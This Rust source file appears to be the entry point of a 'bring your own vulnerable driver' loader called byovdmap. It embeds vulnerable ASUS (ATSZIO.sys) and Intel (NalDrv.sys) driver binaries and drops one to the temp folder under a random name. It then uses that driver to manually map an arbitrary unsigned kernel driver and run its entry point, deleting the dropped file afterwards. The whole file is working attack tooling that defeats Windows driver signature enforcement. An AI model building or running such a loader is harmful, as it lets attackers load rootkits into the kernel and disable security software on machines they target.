use colored::Colorize;
use log::{Level, Log, Metadata, Record};
use rand::distr::Alphanumeric;
use rand::RngExt;

struct CustomLogger;
impl Log for CustomLogger {
    fn enabled(&self, m: &Metadata) -> bool {
        m.target().starts_with("byovdmap")
    }
    fn log(&self, record: &Record) {
        if !record.metadata().target().starts_with("byovdmap") {
            return;
        }
        let message = record.args();
        match record.level() {
            Level::Trace => println!("{} {}", "[.]".dimmed(), message),
            Level::Debug => println!("{} {}", "[*]".blue(), message),
            Level::Info  => println!("{} {}", "[+]".green(), message),
            Level::Warn  => println!("{} {}", "[!]".yellow(), message),
            Level::Error => println!("{} {}", "[-]".red().bold(), message),
        }
    }
    fn flush(&self) {}
}

const ASUS_DRIVER: &[u8] = include_bytes!(r"idrv/bin/ATSZIO.sys");
const INTEL_DRIVER: &[u8] = include_bytes!(r"idrv/bin/NalDrv.sys");

pub struct FileDeleteOnDrop {
    path: String,
}

impl FileDeleteOnDrop {
    pub fn new(path: String) -> Self {
        Self { path }
    }
}

impl Drop for FileDeleteOnDrop {
    fn drop(&mut self) {
        std::fs::remove_file(self.path.clone()).ok();
    }
}

pub fn random_string(len: usize) -> String {
    rand::rng().sample_iter(&Alphanumeric).take(len).map(char::from).collect()
}

#[cfg(feature = "bin")]
mod loader {
    use std::fs::File;
    use std::io::Write;

    use clap::{Parser, ValueEnum};
    use byovdmap_rs::DriverMap;
    use byovdmap_rs::idrv::atszio::AsusDriver;
    use byovdmap_rs::idrv::intel::IntelDriver;
    use byovdmap_rs::mapper::{AllocMode, AllocType, DrvOption, VulnDriverMap};

    use crate::{random_string, FileDeleteOnDrop, INTEL_DRIVER, ASUS_DRIVER, CustomLogger};

    #[derive(Debug, Clone, Copy, ValueEnum)]
    pub enum AllocMd {
        Contiguous,
        Pool,
    }

    #[derive(Debug, Clone, Copy, ValueEnum)]
    pub enum VulDriver {
        Intel,
        Asus,
    }

    #[derive(Parser)]
    pub struct Args {
        /// Path to the input file.
        file: String,
        /// Select the vulnerable driver to use (intel or asus).
        #[arg(short, long, visible_alias = "driver", default_value = "intel")]
        vuln_driver: VulDriver,
        /// Select the memory allocation method.
        #[arg(short, long, default_value = "contiguous")]
        alloc: AllocMd,
        /// Free allocated memory automatically when dropped.
        #[arg(short, long)]
        free_on_drop: bool,
    }

    fn create_map_options<T: DriverMap>(args: &Args) -> DrvOption<'_, T> {
        let mut options = DrvOption::default();
        options.free_on_drop = args.free_on_drop;
        options.alloc_mode = AllocMode::Default(match args.alloc {
            AllocMd::Contiguous => AllocType::Contiguous,
            AllocMd::Pool => AllocType::Pool,
        });

        options
    }

    fn create_temp_driver(data: &[u8]) -> FileDeleteOnDrop {
        let mut path = std::env::temp_dir();
        path.push(random_string(5));
        let temp = FileDeleteOnDrop::new(path.display().to_string());
        let mut file = File::create(&temp.path).unwrap();
        file.write_all(data).unwrap();
        temp
    }

    pub fn inner_main() {
        colored::control::set_virtual_terminal(true).ok();
        log::set_logger(&CustomLogger).unwrap();
        log::set_max_level(log::LevelFilter::Trace);
        let args = Args::parse();
        log::info!("Starting map driver");
        let driver_data = match args.vuln_driver {
            VulDriver::Intel => INTEL_DRIVER,
            VulDriver::Asus => ASUS_DRIVER,
        };

        let temp = create_temp_driver(driver_data);
        let target = std::fs::read(&args.file).unwrap();

        let result = match args.vuln_driver {
            VulDriver::Intel => {
                let intel = IntelDriver::new(&random_string(5), &temp.path).unwrap();
                let options = create_map_options(&args);
                let mapper = VulnDriverMap::new(IntelDriver, temp.path.clone(), intel.device_ctrl(), options).unwrap();
                let mut loader = mapper.map_unsigned_driver(target).unwrap();
                loader.call_entry_point().unwrap()
            }
            VulDriver::Asus => {
                let asus = AsusDriver::new(&random_string(5), &temp.path).unwrap();
                let options = create_map_options(&args);
                let mapper = VulnDriverMap::new(AsusDriver, temp.path.clone(), asus.device_ctrl(), options).unwrap();
                let mut loader = mapper.map_unsigned_driver(target).unwrap();
                loader.call_entry_point().unwrap()
            }
        };
        log::info!("DriverEntry NTSTATUS = {:#x}", result);
    }
}


fn main() {
    #[cfg(feature = "bin")]
    loader::inner_main();
}